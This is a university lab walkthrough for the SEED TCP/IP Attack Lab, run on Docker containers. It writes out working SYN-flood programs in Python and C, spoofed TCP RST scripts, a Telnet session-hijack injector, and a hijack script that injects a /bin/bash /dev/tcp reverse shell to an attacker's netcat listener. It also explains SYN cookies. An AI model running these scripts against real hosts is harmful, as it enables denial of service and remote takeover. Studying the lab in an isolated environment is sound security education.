# SEED Labs: TCP/IP Attack Lab (Step-by-Step Practical & Academic Guide)

> [!NOTE]
> **ACADEMIC & EDUCATIONAL CONTEXT**: This lab guide is strictly for university cybersecurity coursework and academic study using the SEED Labs series developed by Syracuse University / Prof. Wenliang Du. It is designed to understand transport-layer vulnerabilities, kernel state machines, and defensive countermeasures (such as SYN cookies, sequence number randomization, and encrypted channels).

**Course Reference:** Computer & Internet Security / Network Security (SEED Labs)  
**Lab Manual Reference:** [TCP_Attacks.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/TCP_Attacks.pdf)  
**Target Environment:** SEED Ubuntu 20.04 VM (credentials: `seed` / `dees`)  
**VM Working Directory:** `~/.../Labsetup_TCP_attack/` (or `~/Downloads/Labsetup/`)  
**Shared Code Volume:** `./volumes` on VM host <-> `/volumes` inside containers  
**Live Verified Containers & Topology (`10.9.0.0/24`):**
- **Victim Server (`02d387ac9dc5` / `victim-10.9.0.5`):** `10.9.0.5` (Telnet Server on port 23)
- **User 1 Client (`9eb730a0e9f4` / `user1-10.9.0.6`):** `10.9.0.6` (Client logging into Victim)
- **User 2 Client (`227033449b7f` / `user2-10.9.0.7`):** `10.9.0.7` (Secondary Client / Observer)
- **Attacker (`b3ff7a6194c8` / `seed-attacker`):** Attacker host/container (`10.9.0.1` / host mode)

---

## Lab Execution Progress & Task Navigation

| PDF Section | Task Title | Core Educational Objective | Verification Status |
| :--- | :--- | :--- | :--- |
| **Section 2** | Lab Environment Setup | Container orchestration (`dockps`), network inspection, volume mounts | [PASSED] Verified Live |
| **Task 1.1** | Launching Attack Using Python | Scapy SYN flood, queue behavior, handling permissions and cache | [PASSED] Verified Live |
| **Task 1.2** | Launch Attack Using C | Raw socket C program (`synflood.c`), line-rate flooding vs Python | [READY] Next Step |
| **Task 1.3** | Enable SYN Cookie Countermeasure | Kernel state-free defense (`tcp_syncookies=1`), connection resilience | [READY] |
| **Task 2** | TCP RST Attacks on telnet | Terminate active TCP connection via spoofed RST packets (manual & automated) | [READY] |
| **Task 3** | TCP Session Hijacking | Command injection into live Telnet stream via sequence number synchronization | [READY] |
| **Task 4** | Creating Reverse Shell via Hijacking | Interactive reverse shell redirection (`/dev/tcp`) into hijacked session | [READY] |
| **Section 7** | Submission & Deliverables | Analysis of findings, terminal logs, and defensive evaluations | [READY] |

---

## 1. Overview & Theoretical Foundations

### 1.1 The TCP Three-Way Handshake
TCP (RFC 793) is a connection-oriented, reliable transport protocol. Connection establishment requires a three-way synchronization handshake:

```text
   Client (user1: 10.9.0.6)                     Server (victim: 10.9.0.5)
              |                                              |
              | ---------- Step 1: SYN (Seq=x) ------------> | [Server allocates TCB in
              |                                              |  Half-Open Backlog Queue]
              | <--- Step 2: SYN+ACK (Seq=y, Ack=x+1) ------ |
              |                                              |
              | ---------- Step 3: ACK (Ack=y+1) ----------> | [Connection ESTABLISHED;
              |                                              |  TCB moved to Accept Queue]
              v                                              v
```

1. **Step 1 (SYN):** Client selects an Initial Sequence Number ($ISN_c = x$) and sends a `SYN` packet.
2. **Step 2 (SYN+ACK):** Server allocates a **Transmission Control Block (TCB)** in kernel memory in the half-open backlog queue (`SYN-RECV` state), picks $ISN_s = y$, sets `ACK = x + 1`, and replies with `SYN+ACK`.
3. **Step 3 (ACK):** Client sends `ACK = y + 1`. The socket transitions to `ESTABLISHED` and moves to the accept queue.

---

### 1.2 The Core Vulnerabilities Examined in this Lab

1. **SYN Flooding (Resource Exhaustion DoS):**  
   The server allocates memory (TCB) upon receiving Step 1 *before* validating client authenticity. By flooding spoofed SYN packets with unreachable source IPs, the half-open queue saturates, causing legitimate connection attempts to be dropped.
2. **TCP Reset (RST) Attack (Connection Teardown):**  
   The `RST` flag informs the receiver to abort the connection immediately. If an attacker knows or sniffs the source/dest IP and port, and injects a sequence number within the receiver's valid receive window, the connection is instantly severed.
3. **TCP Session Hijacking (Integrity Violation):**  
   Unencrypted TCP sessions (such as Telnet) validate packets solely by matching IP addresses, port numbers, and sequence numbers. An on-path attacker sniffing the stream can inject arbitrary commands with matching sequence numbers.

---

## 2. Lab Environment Setup

### 2.1 Container Setup and Commands

The lab topology consists of four Docker containers on the `10.9.0.0/24` network. 

#### Step 1: Inspect Live Containers

Run on the SEED VM terminal:

```bash
dockps
```

#### Verified Terminal Output:

```text
[11/30/26]seed@VM:~/.../Labsetup_TCP_attack$ dockps
b3ff7a6194c8  seed-attacker
9eb730a0e9f4  user1-10.9.0.6
227033449b7f  user2-10.9.0.7
02d387ac9dc5  victim-10.9.0.5
```

---

### 2.2 About the Attacker Container & Network Modes

- **Shared Volume:** `./volumes` on the VM host is mounted to `/volumes` inside the containers. Code edited on the host is instantly available in the containers.
- **Host Network Mode:** The attacker container `seed-attacker` uses `network_mode: host`. It shares the network namespace with the VM host (`10.9.0.1`), allowing it to sniff all bridge traffic. Attack scripts can be executed either directly on the VM host (with `sudo`) or inside `docksh b3f`.

---

### 2.3 The seed Account & Baseline Connectivity

All containers contain a user account `seed` with password `dees`.

#### Step 2: Test Baseline Connectivity from User 1 (`10.9.0.6`)

Enter the client container:

```bash
docksh 9eb
```

Ping Victim Server (`10.9.0.5`):

```bash
ping -c 2 10.9.0.5
```

Connect to Victim via Telnet:

```bash
telnet 10.9.0.5
```

#### Verified Terminal Output:

```text
[11/30/26]seed@VM:~/.../Labsetup_TCP_attack$ docksh 9eb
root@9eb730a0e9f4:/# telnet 10.9.0.5
Trying 10.9.0.5...
Connected to 10.9.0.5.
Escape character is '^]'.
Ubuntu 20.04.1 LTS
02d387ac9dc5 login: seed
Password: 
Welcome to Ubuntu 20.04.1 LTS (GNU/Linux 5.4.0-54-generic x86_64)
Last login: Mon Nov 30 13:28:59 UTC 2026 from user1-10.9.0.6.net-10.9.0.0 on pts/1
seed@02d387ac9dc5:~$ exit
logout
Connection closed by foreign host.
root@9eb730a0e9f4:/# exit
exit
```

---

## 3. Task 1: SYN Flooding Attack

### 3.1 Task 1.1: Launching the Attack Using Python

> **Objective:** Launch a SYN flood against `10.9.0.5:23` using Scapy with randomized source IP addresses, source ports, and sequence numbers.

---

#### Step 1: Configure Victim Server Queue Parameters

Open a terminal into Victim Server (`02d387ac9dc5`):

```bash
docksh 02d
```

1. Disable SYN cookies for initial baseline testing:
```bash
sysctl -w net.ipv4.tcp_syncookies=0
```

2. Check default backlog size:
```bash
sysctl net.ipv4.tcp_max_syn_backlog
```

3. Reduce backlog queue to 80 (to make queue saturation observable):
```bash
sysctl -w net.ipv4.tcp_max_syn_backlog=80
```

4. Check and flush the TCP metrics cache (prevents 25% queue reservation for past clients):
```bash
ip tcp_metrics show
```
```bash
ip tcp_metrics flush
```

#### Verified Terminal Output:

```text
root@02d387ac9dc5:/# sysctl -a | grep syncookies
net.ipv4.tcp_syncookies = 0
root@02d387ac9dc5:/# sysctl net.ipv4.tcp_max_syn_backlog
net.ipv4.tcp_max_syn_backlog = 128
root@02d387ac9dc5:/# sysctl -w net.ipv4.tcp_max_syn_backlog=80
net.ipv4.tcp_max_syn_backlog = 80
root@02d387ac9dc5:/# ip tcp_metrics show
10.9.0.6 age 189.268sec source 10.9.0.5
root@02d387ac9dc5:/# ip tcp_metrics flush
```

---

#### Step 2: Create the Python Exploit (`volumes/synflood.py`)

On the **SEED VM Host**, write the Scapy script into the shared volume:

```bash
cat << 'EOF' > volumes/synflood.py
#!/usr/bin/env python3
"""
Task 1.1: SYN Flooding Attack Script
Target: Victim Server (10.9.0.5) on Telnet port 23
"""
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits
import sys

TARGET_IP = "10.9.0.5"
TARGET_PORT = 23

print(f"[*] Starting SYN flood against {TARGET_IP}:{TARGET_PORT}...")
print("[*] Generating randomized source IPs, source ports, and sequence numbers.")
print("[*] Press Ctrl+C to terminate the attack.")

# Base template packet
ip = IP(dst=TARGET_IP)
tcp = TCP(dport=TARGET_PORT, flags='S')
pkt = ip / tcp

count = 0
try:
    while True:
        pkt[IP].src = str(IPv4Address(getrandbits(32)))
        pkt[TCP].sport = getrandbits(16)
        pkt[TCP].seq = getrandbits(32)
        send(pkt, verbose=0)
        count += 1
        if count % 500 == 0:
            print(f"[*] Sent {count} spoofed SYN packets...")
except KeyboardInterrupt:
    print(f"\n[*] Attack stopped. Total packets transmitted: {count}")
EOF
chmod +x volumes/synflood.py
```

---

#### Step 3: Handling Permissions & Launching Attack

When running raw socket programs as standard user `seed`, Linux enforces security boundaries:

```text
[11/30/26]seed@VM:~/.../Labsetup_TCP_attack$ python3 volumes/synflood.py
PermissionError: [Errno 1] Operation not permitted
```

**Resolution:** Raw network socket creation requires `CAP_NET_RAW` privileges. Run with `sudo` on the VM Host or run inside the attacker container `seed-attacker`:

```bash
sudo python3 volumes/synflood.py
```

#### Verified Terminal Output:

```text
[11/30/26]seed@VM:~/.../Labsetup_TCP_attack$ sudo python3 volumes/synflood.py
[*] Starting SYN flood against 10.9.0.5:23...
[*] Generating randomized source IPs, source ports, and sequence numbers.
[*] Press Ctrl+C to terminate the attack.
[*] Sent 500 spoofed SYN packets...
[*] Sent 1000 spoofed SYN packets...
[*] Sent 1500 spoofed SYN packets...
[*] Sent 2000 spoofed SYN packets...
[*] Sent 2500 spoofed SYN packets...
[*] Sent 3000 spoofed SYN packets...
[*] Sent 3500 spoofed SYN packets...
[*] Sent 4000 spoofed SYN packets...
[*] Sent 4500 spoofed SYN packets...
[*] Sent 5000 spoofed SYN packets...
```

---

#### Step 4: Investigating the Queue & Packet Routing Diagnostics

Inside Victim Server (`docksh 02d`), you ran:

```text
root@02d387ac9dc5:/# ss -lnt
State  Recv-Q Send-Q Local Address:Port   Peer Address:Port
LISTEN 0      128          0.0.0.0:23          0.0.0.0:*
```

> **Educational Finding:** `ss -lnt` displays listening sockets (`LISTEN`), where `Send-Q` represents the `listen()` backlog limit (128). It does **not** display half-open connections.

To monitor connections in the half-open **`SYN-RECV`** state:

```bash
netstat -nat | grep SYN_RECV
```
or
```bash
ss -n state syn-recv sport = :23
```

#### Why `netstat -tna | grep SYN_RECV` Showed 0 (The Packet Routing Issue):
When Scapy sends packets from the VM host with randomized source IPs, the Linux host routing table may route packets through the default NAT interface (`enp0s3`) rather than the Docker bridge.

To ensure packets route directly across `10.9.0.0/24`, execute the script inside `seed-attacker` (`docksh b3f`):

```bash
docksh b3f
```

Inside `seed-attacker`:

```bash
python3 /volumes/synflood.py
```

On Victim Server (`docksh 02d`), verify incoming packets:

```bash
tcpdump -i eth0 -n "tcp port 23" -c 10
```

---

### 3.2 Task 1.2: Launch the Attack Using C

> **Objective:** The manual notes that Python/Scapy creates user-space overhead (~100 pkt/s). The victim kernel retransmits SYN-ACK 5 times and frees expired slots faster than Python can fill them. Compile and execute `synflood.c` to send tens of thousands of packets per second using raw sockets.

---

#### Step 1: Write and Compile `volumes/synflood.c`

On the **SEED VM Host**:

```bash
cat << 'EOF' > volumes/synflood.c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <errno.h>
#include <netinet/tcp.h>
#include <netinet/ip.h>
#include <arpa/inet.h>
#include <unistd.h>

#define PCKT_LEN 8192

struct pseudo_header {
    u_int32_t source_address;
    u_int32_t dest_address;
    u_int8_t placeholder;
    u_int8_t protocol;
    u_int16_t tcp_length;
};

unsigned short csum(unsigned short *ptr, int nbytes) {
    long sum = 0;
    unsigned short oddbyte;
    short answer;

    while (nbytes > 1) {
        sum += *ptr++;
        nbytes -= 2;
    }
    if (nbytes == 1) {
        oddbyte = 0;
        *((u_char *)&oddbyte) = *(u_char *)ptr;
        sum += oddbyte;
    }
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    answer = (short)~sum;
    return answer;
}

int main(int argc, char *argv[]) {
    if (argc < 3) {
        printf("Usage: %s <Target IP> <Target Port>\n", argv[0]);
        exit(1);
    }

    char *target_ip = argv[1];
    int target_port = atoi(argv[2]);

    int sock = socket(PF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("Error creating raw socket");
        exit(1);
    }

    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("Error setting IP_HDRINCL");
        exit(1);
    }

    char datagram[PCKT_LEN];
    memset(datagram, 0, PCKT_LEN);

    struct iphdr *iph = (struct iphdr *)datagram;
    struct tcphdr *tcph = (struct tcphdr *)(datagram + sizeof(struct iphdr));
    struct sockaddr_in sin;
    struct pseudo_header psh;

    sin.sin_family = AF_INET;
    sin.sin_port = htons(target_port);
    sin.sin_addr.s_addr = inet_addr(target_ip);

    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = sizeof(struct iphdr) + sizeof(struct tcphdr);
    iph->id = htons(54321);
    iph->frag_off = 0;
    iph->ttl = 64;
    iph->protocol = IPPROTO_TCP;
    iph->daddr = inet_addr(target_ip);

    tcph->dest = htons(target_port);
    tcph->doff = 5;
    tcph->fin = 0;
    tcph->syn = 1;
    tcph->rst = 0;
    tcph->psh = 0;
    tcph->ack = 0;
    tcph->urg = 0;
    tcph->window = htons(5840);
    tcph->urg_ptr = 0;

    printf("[*] High-speed C SYN flood targeting %s:%d...\n", target_ip, target_port);

    while (1) {
        iph->saddr = (in_addr_t)rand();
        tcph->source = htons(rand() % 65535);
        tcph->seq = htonl(rand());

        iph->check = 0;
        iph->check = csum((unsigned short *)datagram, iph->tot_len);

        psh.source_address = iph->saddr;
        psh.dest_address = sin.sin_addr.s_addr;
        psh.placeholder = 0;
        psh.protocol = IPPROTO_TCP;
        psh.tcp_length = htons(sizeof(struct tcphdr));

        int psize = sizeof(struct pseudo_header) + sizeof(struct tcphdr);
        char *pseudogram = malloc(psize);
        memcpy(pseudogram, (char *)&psh, sizeof(struct pseudo_header));
        memcpy(pseudogram + sizeof(struct pseudo_header), tcph, sizeof(struct tcphdr));

        tcph->check = 0;
        tcph->check = csum((unsigned short *)pseudogram, psize);
        free(pseudogram);

        if (sendto(sock, datagram, iph->tot_len, 0, (struct sockaddr *)&sin, sizeof(sin)) < 0) {
            perror("sendto failed");
        }
    }
    close(sock);
    return 0;
}
EOF
```

Compile the program:

```bash
gcc -O2 -o volumes/synflood volumes/synflood.c
```

---

#### Step 2: Restore Queue to 128 and Launch Attack

1. Inside Victim Server (`docksh 02d`): Restore queue to 128 and flush metrics:
```bash
sysctl -w net.ipv4.tcp_max_syn_backlog=128
```
```bash
ip tcp_metrics flush
```

2. On VM Host: Launch the high-speed C flood:
```bash
sudo ./volumes/synflood 10.9.0.5 23
```

3. Inside Victim Server (`docksh 02d`): Observe queue saturation:
```bash
ss -n state syn-recv sport = :23 | wc -l
```
*(The count immediately hits ~96-128 capacity)*

4. Inside User 1 Client (`docksh 9eb`): Attempt legitimate Telnet:
```bash
telnet 10.9.0.5
```
*(Hangs at `Trying 10.9.0.5...` - Denial of Service achieved!)*

---

### 3.3 Task 1.3: Enable the SYN Cookie Countermeasure

> **Objective:** Enable kernel SYN Cookies (`net.ipv4.tcp_syncookies=1`) and observe how cryptographic state encoding allows legitimate connections to succeed under active flooding without consuming server memory.

#### Step 1: Enable SYN Cookies on Victim Server

Inside Victim Server (`docksh 02d`):

```bash
sysctl -w net.ipv4.tcp_syncookies=1
```

```bash
sysctl -a | grep syncookies
```

#### Step 2: Test Connection Under Attack

1. Keep the C synflood running in the background.
2. Inside User 1 (`docksh 9eb`), connect via Telnet:
```bash
telnet 10.9.0.5
```

> **Observation:** User 1 connects immediately without delay despite thousands of spoofed SYN packets hitting the server. The server reconstructs state from the ACK cookie!

To stop the C synflood process on the VM Host:

```bash
sudo killall synflood
```

---

## 4. Task 2: TCP RST Attacks on telnet Connections

> **Objective:** Terminate an established Telnet connection between User 1 (`10.9.0.6`) and Victim Server (`10.9.0.5`) by injecting a spoofed TCP RST packet with matching sequence numbers.

---

### 4.1 Manual TCP RST Attack

#### Step 1: Establish Live Telnet Connection
Inside User 1 (`docksh 9eb`):

```bash
telnet 10.9.0.5
```
Log in as `seed` / `dees`, and run `pwd`. Keep session open.

#### Step 2: Sniff Packet to Identify Sequence Numbers
On the **SEED VM Host**:

```bash
sudo tcpdump -i any -nn -vv "tcp and host 10.9.0.5 and port 23" -c 5
```

Press `Enter` in the Telnet session. Record from the captured frame:
- `Source Port`: e.g. `48294`
- `Next Sequence Number`: e.g. `1234567890`

#### Step 3: Send Spoofed RST via Scapy (`volumes/rst_manual.py`)
On the **SEED VM Host**:

```bash
cat << 'EOF' > volumes/rst_manual.py
#!/usr/bin/env python3
from scapy.all import IP, TCP, send

SRC_IP   = "10.9.0.6" # User 1 Client
DST_IP   = "10.9.0.5" # Victim Server
SRC_PORT = 48294      # <-- Replace with captured port
DST_PORT = 23         # Telnet port
SEQ_NUM  = 1234567890 # <-- Replace with captured Seq

ip  = IP(src=SRC_IP, dst=DST_IP)
tcp = TCP(sport=SRC_PORT, dport=DST_PORT, flags="R", seq=SEQ_NUM)
send(ip/tcp, verbose=1)
EOF
chmod +x volumes/rst_manual.py
```

Run script:

```bash
sudo python3 volumes/rst_manual.py
```

Press `Enter` in User 1's Telnet terminal.  
**Result:** Session dies immediately with `Connection closed by foreign host.`

---

### 4.2 Automated Sniff-and-Spoof TCP RST Attack

Create `volumes/rst_auto.py` on the VM Host to terminate sessions automatically:

```bash
cat << 'EOF' > volumes/rst_auto.py
#!/usr/bin/env python3
from scapy.all import *

def spoof_rst(pkt):
    if IP in pkt and TCP in pkt:
        ip, tcp = pkt[IP], pkt[TCP]
        if tcp.flags == 'R':
            return
        next_seq = tcp.seq + len(tcp.payload)
        
        # RST to Server
        rst_server = IP(src=ip.src, dst=ip.dst) / TCP(sport=tcp.sport, dport=tcp.dport, flags="R", seq=next_seq)
        send(rst_server, verbose=0)
        
        # RST to Client
        rst_client = IP(src=ip.dst, dst=ip.src) / TCP(sport=tcp.dport, dport=tcp.sport, flags="R", seq=tcp.ack)
        send(rst_client, verbose=0)
        print(f"[!] RST fired against {ip.dst}:{tcp.dport} (Seq={next_seq})")

print("[*] Monitoring Telnet connections (10.9.0.6 -> 10.9.0.5:23)...")
sniff(filter="tcp and src host 10.9.0.6 and dst host 10.9.0.5 and dst port 23", prn=spoof_rst)
EOF
chmod +x volumes/rst_auto.py
```

Run daemon:

```bash
sudo python3 volumes/rst_auto.py
```

Now try `telnet 10.9.0.5` from User 1 (`docksh 9eb`). The connection is terminated instantly.

---

## 5. Task 3: TCP Session Hijacking

> **Objective:** Inject a malicious command into an established, authenticated Telnet session between User 1 (`10.9.0.6`) and Victim Server (`10.9.0.5`) so the server executes it.

---

### Step 1: Establish Session and Sniff Active Sequence Numbers

1. Inside User 1 (`docksh 9eb`): Log into Telnet:
```bash
telnet 10.9.0.5
```

2. On VM Host: Sniff the packets:
```bash
sudo tcpdump -i any -nn -vv "tcp and host 10.9.0.5 and port 23" -c 5
```

3. Type `pwd` in Telnet. Identify:
   - `Source Port`: e.g. `52140`
   - `Seq`: e.g. `1000`
   - `Ack`: e.g. `2000`
   - `Next Seq` = $\text{Seq} + \text{Payload length} = 1010$

---

### Step 2: Create Hijack Script (`volumes/hijack.py`)

On the **SEED VM Host**:

```bash
cat << 'EOF' > volumes/hijack.py
#!/usr/bin/env python3
from scapy.all import *

CLIENT_IP   = "10.9.0.6" # User 1
SERVER_IP   = "10.9.0.5" # Victim Server
CLIENT_PORT = 52140      # <-- Replace with client port
SERVER_PORT = 23

NEXT_SEQ = 1010          # <-- Replace with calculated Next Seq
NEXT_ACK = 2000          # <-- Replace with captured Ack

# Include \r (Carriage Return) to trigger Enter key execution in shell
COMMAND = "\r touch /tmp/hijacked_by_mallory.txt\r"

ip  = IP(src=CLIENT_IP, dst=SERVER_IP)
tcp = TCP(sport=CLIENT_PORT, dport=SERVER_PORT, flags="PA", seq=NEXT_SEQ, ack=NEXT_ACK)
send(ip / tcp / COMMAND, verbose=1)
print(f"[*] Injected: {COMMAND.strip()}")
EOF
chmod +x volumes/hijack.py
```

Run the exploit:

```bash
sudo python3 volumes/hijack.py
```

---

### Step 3: Verify Command Execution on Victim Server

Inside Victim Server (`docksh 02d`):

```bash
ls -la /tmp/hijacked_by_mallory.txt
```

> **Observation:** The file exists. Notice that User 1's terminal freezes because sequence numbers are now desynchronized, triggering an **ACK storm**.

---

## 6. Task 4: Creating Reverse Shell using TCP Session Hijacking

> **Objective:** Instead of single blind commands, hijack the session to execute a Bash command that redirects standard input and output over a TCP connection back to a Netcat listener on the attacker machine (`10.9.0.1:9090`).

### Understanding the Reverse Shell Command
```bash
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```
- `/bin/bash -i`: Interactive shell.
- `> /dev/tcp/10.9.0.1/9090`: Redirects `stdout` (FD 1) to network socket.
- `0<&1`: Duplicates `stdout` to `stdin` (FD 0), so received network data is executed as input.
- `2>&1`: Duplicates `stdout` to `stderr` (FD 2), redirecting error output.

---

### Step 1: Start Netcat Listener on Attacker (`10.9.0.1`)

Open Terminal 1 on the **SEED VM Host**:

```bash
nc -lnv 9090
```

---

### Step 2: Create Automated Reverse Shell Hijacker (`volumes/revshell_hijack.py`)

Open Terminal 2 on the **SEED VM Host**:

```bash
cat << 'EOF' > volumes/revshell_hijack.py
#!/usr/bin/env python3
from scapy.all import *

ATTACKER_IP   = "10.9.0.1"
ATTACKER_PORT = 9090

def inject_revshell(pkt):
    if IP in pkt and TCP in pkt:
        ip, tcp = pkt[IP], pkt[TCP]
        if ip.src == "10.9.0.6" and ip.dst == "10.9.0.5" and tcp.dport == 23:
            next_seq = tcp.seq + len(tcp.payload)
            rev_cmd = f"\r/bin/bash -i > /dev/tcp/{ATTACKER_IP}/{ATTACKER_PORT} 0<&1 2>&1\r"
            
            spoofed_pkt = IP(src=ip.src, dst=ip.dst) / \
                          TCP(sport=tcp.sport, dport=tcp.dport, flags="PA", seq=next_seq, ack=tcp.ack) / \
                          rev_cmd
            send(spoofed_pkt, verbose=0)
            print("[+] Injected reverse shell payload!")
            sys.exit(0)

print("[*] Monitoring for Telnet traffic (10.9.0.6 -> 10.9.0.5:23)...")
sniff(filter="tcp and src host 10.9.0.6 and dst host 10.9.0.5 and dst port 23", prn=inject_revshell, count=10)
EOF
chmod +x volumes/revshell_hijack.py
```

---

### Step 3: Execute Attack & Receive Shell

1. On VM Host: Start the automated hijacker:
```bash
sudo python3 volumes/revshell_hijack.py
```

2. Inside User 1 (`docksh 9eb`): Press `Enter` or type `ls` in the active Telnet session.

3. In Terminal 1 (Netcat Listener on VM Host): Observe the incoming shell:
```text
Connection received on 10.9.0.5 48290
seed@02d387ac9dc5:/$
```

4. Inside the shell, verify target identity:
```bash
id
```
```bash
hostname
```

---

## 7. Submission & Deliverables Checklist

- [ ] **Task 1.1:** Screenshot of `sysctl -w net.ipv4.tcp_max_syn_backlog=80`, `ip tcp_metrics flush`, and Scapy attack output (`sudo python3 volumes/synflood.py`). Explanation of why `CAP_NET_RAW` / `sudo` was required and how packets are routed.
- [ ] **Task 1.2:** Compilation of `synflood.c`, terminal output of `./volumes/synflood 10.9.0.5 23`, and screenshot of queue saturation via `ss -n state syn-recv sport = :23`. Comparison between C raw sockets and Python Scapy performance.
- [ ] **Task 1.3:** Screenshot of `sysctl -w net.ipv4.tcp_syncookies=1` and proof that User 1 connects successfully during active flooding. Theoretical explanation of cryptographic hash encoding in Initial Sequence Numbers.
- [ ] **Task 2:** Screenshot of captured Telnet sequence numbers, output of `rst_manual.py` or `rst_auto.py`, and `Connection closed by foreign host` on User 1.
- [ ] **Task 3:** Screenshot of `/tmp/hijacked_by_mallory.txt` on Victim Server and technical analysis of the frozen terminal and ACK storm.
- [ ] **Task 4:** Dissection of the `/bin/bash -i > /dev/tcp/...` redirection tokens, screenshot of Netcat receiving the shell from `10.9.0.5`, and output of `id` and `hostname`.
